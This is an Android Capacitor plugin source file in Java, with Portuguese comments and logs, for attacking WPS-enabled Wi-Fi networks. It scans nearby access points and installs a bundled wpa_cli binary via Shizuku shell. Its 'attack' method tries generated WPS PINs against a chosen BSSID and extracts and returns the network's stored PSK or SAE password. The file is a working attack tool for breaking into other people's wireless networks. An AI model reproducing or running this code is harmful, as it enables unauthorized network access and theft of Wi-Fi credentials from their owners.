package com.wifilab.app;

import android.Manifest;
import android.content.Context;
import android.net.wifi.ScanResult;
import android.net.wifi.WifiManager;
import com.getcapacitor.JSArray;
import com.getcapacitor.JSObject;
import com.getcapacitor.Plugin;
import com.getcapacitor.PluginCall;
import com.getcapacitor.PluginMethod;
import com.getcapacitor.annotation.CapacitorPlugin;
import com.getcapacitor.annotation.Permission;
import java.util.ArrayList;
import java.util.Comparator;
import java.util.List;
import java.util.Locale;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

@CapacitorPlugin(
  name = "Wps",
  permissions = {
    @Permission(alias = "nearby", strings = { "android.permission.NEARBY_WIFI_DEVICES" }),
    @Permission(alias = "loc", strings = {
      Manifest.permission.ACCESS_FINE_LOCATION,
      Manifest.permission.ACCESS_COARSE_LOCATION
    })
  }
)
public class WpsPlugin extends Plugin {

  private static final String[] CLI_PATHS = {
    "/system/bin/wpa_cli", "/system/xbin/wpa_cli",
    "/vendor/bin/wpa_cli", "/system_ext/bin/wpa_cli"
  };

  private static final String WCLI = "/data/local/tmp/wcli";

  private static final String[] SOCKET_DIRS = {
    "/data/misc/wifi/sockets",
    "/data/vendor/wifi/wpa/sockets",
    "/data/vendor/wifi/sockets",
    "/data/misc/wifi/wpa_supplicant"
  };

  private String cliPath;
  private boolean usingWcli;
  private String suppDir;
  private String suppIface;
  private volatile boolean cancelled;

  @Override
  public void load(){
    try { ShizukuHelper.install(); } catch (Throwable ignored) {}
  }

  @Override
  protected void handleOnDestroy(){
    try { ShizukuHelper.uninstall(); } catch (Throwable ignored) {}
  }

  private WifiManager wm(){
    return (WifiManager) getContext().getApplicationContext().getSystemService(Context.WIFI_SERVICE);
  }

  private void log(String s){
    JSObject o = new JSObject();
    o.put("line", s);
    getActivity().runOnUiThread(() -> notifyListeners("log", o));
  }

  private static void sleep(long ms){
    try { Thread.sleep(ms); } catch (InterruptedException ignored) {}
  }

  private ShizukuHelper.R cli(String cmd, long timeout){
    String full = usingWcli
      ? cliPath + " '" + suppDir + "/" + suppIface + "' " + cmd
      : cliPath + " -p '" + suppDir + "' -i '" + suppIface + "' " + cmd;
    return ShizukuHelper.exec(full, timeout);
  }

  private String readAssetBase64(String name) throws Exception {
    java.io.InputStream in = getContext().getAssets().open(name);
    java.io.ByteArrayOutputStream bos = new java.io.ByteArrayOutputStream();
    byte[] buf = new byte[8192];
    int n;
    while ((n = in.read(buf)) > 0) bos.write(buf, 0, n);
    in.close();
    return android.util.Base64.encodeToString(bos.toByteArray(), android.util.Base64.NO_WRAP);
  }

  private boolean ensureCli(){
    for (String c : CLI_PATHS){
      ShizukuHelper.R r = ShizukuHelper.exec("test -x '" + c + "' && echo ok", 5000);
      if (r.ok() && r.out.contains("ok")) { cliPath = c; usingWcli = false; return true; }
    }

    usingWcli = true;
    cliPath = WCLI;

    ShizukuHelper.R have = ShizukuHelper.exec("test -x '" + WCLI + "' && echo ok", 5000);
    if (have.ok() && have.out.contains("ok")) return true;

    String b64;
    try {
      b64 = readAssetBase64("wcli");
    } catch (Throwable t) {
      log("falha ao ler wcli do apk: " + t);
      return false;
    }
    log("instalando wcli (" + b64.length() + " chars)");

    ShizukuHelper.R put = ShizukuHelper.exec(
      "echo '" + b64 + "' | base64 -d > '" + WCLI + "' && chmod 755 '" + WCLI + "'", 30000);
    if (!put.ok()){ log("falha ao instalar wcli: " + put.text()); return false; }

    ShizukuHelper.R chk = ShizukuHelper.exec("test -x '" + WCLI + "' && echo ok", 5000);
    if (!chk.ok() || !chk.out.contains("ok")){ log("wcli nao ficou executavel"); return false; }

    log("wcli instalado");
    return true;
  }

  private void logDiag(){
    log("--- diagnostico ---");
    log("grupos: " + ShizukuHelper.exec("id -G", 8000).text());
    log("proc: " + ShizukuHelper.exec("ps -A | grep -i wpa", 8000).text());
    log("prop: " + ShizukuHelper.exec("getprop | grep -i supplicant", 8000).text());
    for (String d : SOCKET_DIRS){
      ShizukuHelper.R ls = ShizukuHelper.exec("ls -la '" + d + "' 2>&1", 8000);
      log("== " + d + " code=" + ls.code);
      log(ls.text());
      for (String raw : ls.out.split("\n")){
        String[] parts = raw.trim().split("\\s+");
        if (parts.length == 0) continue;
        String name = parts[parts.length - 1];
        if (!name.matches("^wlan\\d+.*")) continue;
        ShizukuHelper.R p = ShizukuHelper.exec(WCLI + " '" + d + "/" + name + "' PING", 8000);
        log("PING " + name + " code=" + p.code + " out=" + p.out.trim() + " err=" + p.err.trim());
      }
    }
    log("--- fim ---");
  }

  // ---------- status ----------
  @PluginMethod
  public void status(PluginCall call){
    JSObject o = new JSObject();
    o.put("running", ShizukuHelper.running());
    o.put("granted", ShizukuHelper.granted());
    o.put("cli", cliPath);
    o.put("dir", suppDir);
    o.put("iface", suppIface);
    call.resolve(o);
  }

  @PluginMethod
  public void requestScanPermission(PluginCall call){
    requestPermissionForAlias("nearby", call, "permCb");
  }

  @com.getcapacitor.annotation.PermissionCallback
  private void permCb(PluginCall call){
    requestPermissionForAlias("loc", call, "permCb2");
  }

  @com.getcapacitor.annotation.PermissionCallback
  private void permCb2(PluginCall call){ call.resolve(); }

  // ---------- varredura ----------
  @PluginMethod
  public void scanWps(PluginCall call){
    WifiManager m = wm();
    if (m == null){ call.reject("WifiManager indisponivel"); return; }
    m.startScan();
    List<ScanResult> res;
    try { res = m.getScanResults(); }
    catch (Throwable t) { call.reject("scan falhou: " + t.getMessage()); return; }

    List<ScanResult> hit = new ArrayList<>();
    for (ScanResult s : res)
      if (s.capabilities != null && s.capabilities.toUpperCase(Locale.US).contains("[WPS]"))
        hit.add(s);
    hit.sort(Comparator.comparingInt((ScanResult s) -> s.level).reversed());

    JSArray arr = new JSArray();
    for (ScanResult s : hit){
      JSObject o = new JSObject();
      o.put("ssid", s.SSID == null ? "" : s.SSID);
      o.put("bssid", s.BSSID);
      o.put("rssi", s.level);
      o.put("frequency", s.frequency);
      o.put("capabilities", s.capabilities);
      arr.put(o);
    }
    JSObject r = new JSObject();
    r.put("networks", arr);
    r.put("total", res.size());
    call.resolve(r);
  }

  @PluginMethod
  public void candidates(PluginCall call){
    String bssid = call.getString("bssid");
    String ssid = call.getString("ssid", "");
    if (bssid == null){ call.reject("bssid obrigatorio"); return; }
    JSArray arr = new JSArray();
    for (String p : WpsPin.candidates(bssid, ssid)) arr.put(p);
    JSObject r = new JSObject();
    r.put("pins", arr);
    call.resolve(r);
  }

  // ---------- supplicant ----------
  private boolean bindSupplicant(){
    suppDir = null;
    suppIface = null;
    if (!ShizukuHelper.granted()) return false;
    if (!ensureCli()) return false;

    for (String d : SOCKET_DIRS){
      ShizukuHelper.R ls = ShizukuHelper.exec("ls '" + d + "' 2>/dev/null", 6000);
      if (!ls.ok()) continue;
      for (String raw : ls.out.split("\n")){
        String name = raw.trim();
        if (!name.matches("^wlan\\d+.*")) continue;
        suppDir = d;
        suppIface = name;
        ShizukuHelper.R pong = cli("PING", 6000);
        if (pong.out.contains("PONG")) return true;
        suppDir = null;
        suppIface = null;
      }
    }
    return false;
  }

  // ---------- esquecer rede atual ----------
  @PluginMethod
  public void forgetCurrent(PluginCall call){
    getBridge().executeOnMainThread(() -> new Thread(() -> {
      String st = ShizukuHelper.exec("cmd wifi status", 12000).out;
      Matcher m = Pattern.compile("SSID:\\s*\"?([^\"\\n]+)\"?").matcher(st);
      if (!m.find()){ call.reject("nao achei rede conectada"); return; }
      String ssid = m.group(1).trim();

      String nets = ShizukuHelper.exec("cmd wifi list-networks", 12000).out;
      String id = null;
      for (String line : nets.split("\n")){
        if (!line.contains(ssid)) continue;
        Matcher n = Pattern.compile("(\\d+)").matcher(line);
        if (n.find()) { id = n.group(1); break; }
      }
      if (id == null){ call.reject("nao achei o id da rede " + ssid); return; }

      ShizukuHelper.R r = ShizukuHelper.exec("cmd wifi forget-network " + id, 12000);
      if (!r.ok()){ call.reject("forget falhou: " + r.text()); return; }
      JSObject o = new JSObject();
      o.put("ssid", ssid);
      o.put("out", r.text());
      call.resolve(o);
    }).start());
  }

  @PluginMethod
  public void cancel(PluginCall call){
    cancelled = true;
    call.resolve();
  }

  // ---------- ataque ----------
  @PluginMethod
  public void attack(PluginCall call){
    final String bssid = call.getString("bssid");
    final String ssid = call.getString("ssid", "");
    if (bssid == null){ call.reject("bssid obrigatorio"); return; }
    getBridge().executeOnMainThread(() -> new Thread(() -> runAttack(call, bssid, ssid)).start());
  }

  private void runAttack(PluginCall call, String bssid, String ssid){
    cancelled = false;
    if (!ShizukuHelper.granted()){ call.reject("shizuku sem permissao"); return; }
    if (!bindSupplicant()){
      log("nao consegui falar com o supplicant");
      logDiag();
      call.reject("nao consegui falar com o supplicant");
      return;
    }

    log("supplicant: " + suppDir + " / " + suppIface);
    log("cli: " + cliPath);
    cli("WPS_CANCEL", 8000);
    sleep(800);

    List<String> pins = WpsPin.candidates(bssid, ssid);
    log(pins.size() + " PINs candidatos");
    long deadline = System.currentTimeMillis() + 12L * 60_000L;

    for (int i = 0; i < pins.size(); i++){
      if (cancelled){ call.reject("cancelado"); return; }
      if (System.currentTimeMillis() > deadline){ call.reject("tempo esgotado"); return; }

      String pin = pins.get(i);
      log("[" + (i + 1) + "/" + pins.size() + "] PIN " + pin);
      ShizukuHelper.R r = cli("WPS_PIN " + bssid + " " + pin, 12000);
      if (!r.out.contains("OK")){ log("  recusado: " + r.text()); continue; }

      String state = "timeout";
      for (int t = 0; t < 22; t++){
        sleep(1500);
        if (cancelled) break;
        String st = cli("STATUS", 6000).out;
        if (st.contains("wpa_state=COMPLETED")) { state = "ok"; break; }
        if (st.contains("WPS_FAIL") || st.contains("WPS_TIMEOUT")) { state = "fail"; break; }
      }

      if ("ok".equals(state)){
        log("  conectado, lendo chave");
        String psk = readKey(bssid);
        if (psk != null){
          cli("SAVE_CONFIG", 8000);
          JSObject res = new JSObject();
          res.put("ssid", ssid);
          res.put("bssid", bssid);
          res.put("psk", psk);
          res.put("pin", pin);
          call.resolve(res);
          return;
        }
        log("  conectou mas a chave nao foi lida");
      } else {
        log("  " + state);
      }

      cli("WPS_CANCEL", 8000);
      sleep(1200);
    }
    call.reject("nenhum PIN funcionou");
  }

  private String readKey(String bssid){
    String nets = cli("LIST_NETWORKS", 10000).out;
    String id = null;
    for (String line : nets.split("\n")){
      if (!line.toLowerCase(Locale.US).contains(bssid.toLowerCase(Locale.US))) continue;
      String head = line.split("\t")[0].trim();
      if (head.matches("\\d+")) { id = head; break; }
    }
    if (id == null) return null;

    cli("ENABLE_NETWORK " + id, 8000);
    cli("SELECT_NETWORK " + id, 8000);
    sleep(2500);

    for (String f : new String[]{ "psk", "sae_password" }){
      String raw = cli("GET_NETWORK " + id + " " + f, 8000).out;
      int idx = raw.indexOf(f + "=");
      if (idx < 0) continue;
      String v = raw.substring(idx + f.length() + 1).trim().replace("\"", "");
      if (v.isEmpty() || v.equals("<none>")) continue;
      if (v.matches("[0-9a-fA-F]{64}")) return hexToAscii(v);
      return v;
    }
    return null;
  }

  private static String hexToAscii(String hex){
    StringBuilder sb = new StringBuilder();
    for (int i = 0; i < hex.length(); i += 2)
      sb.append((char) Integer.parseInt(hex.substring(i, i + 2), 16));
    return sb.toString();
  }
}
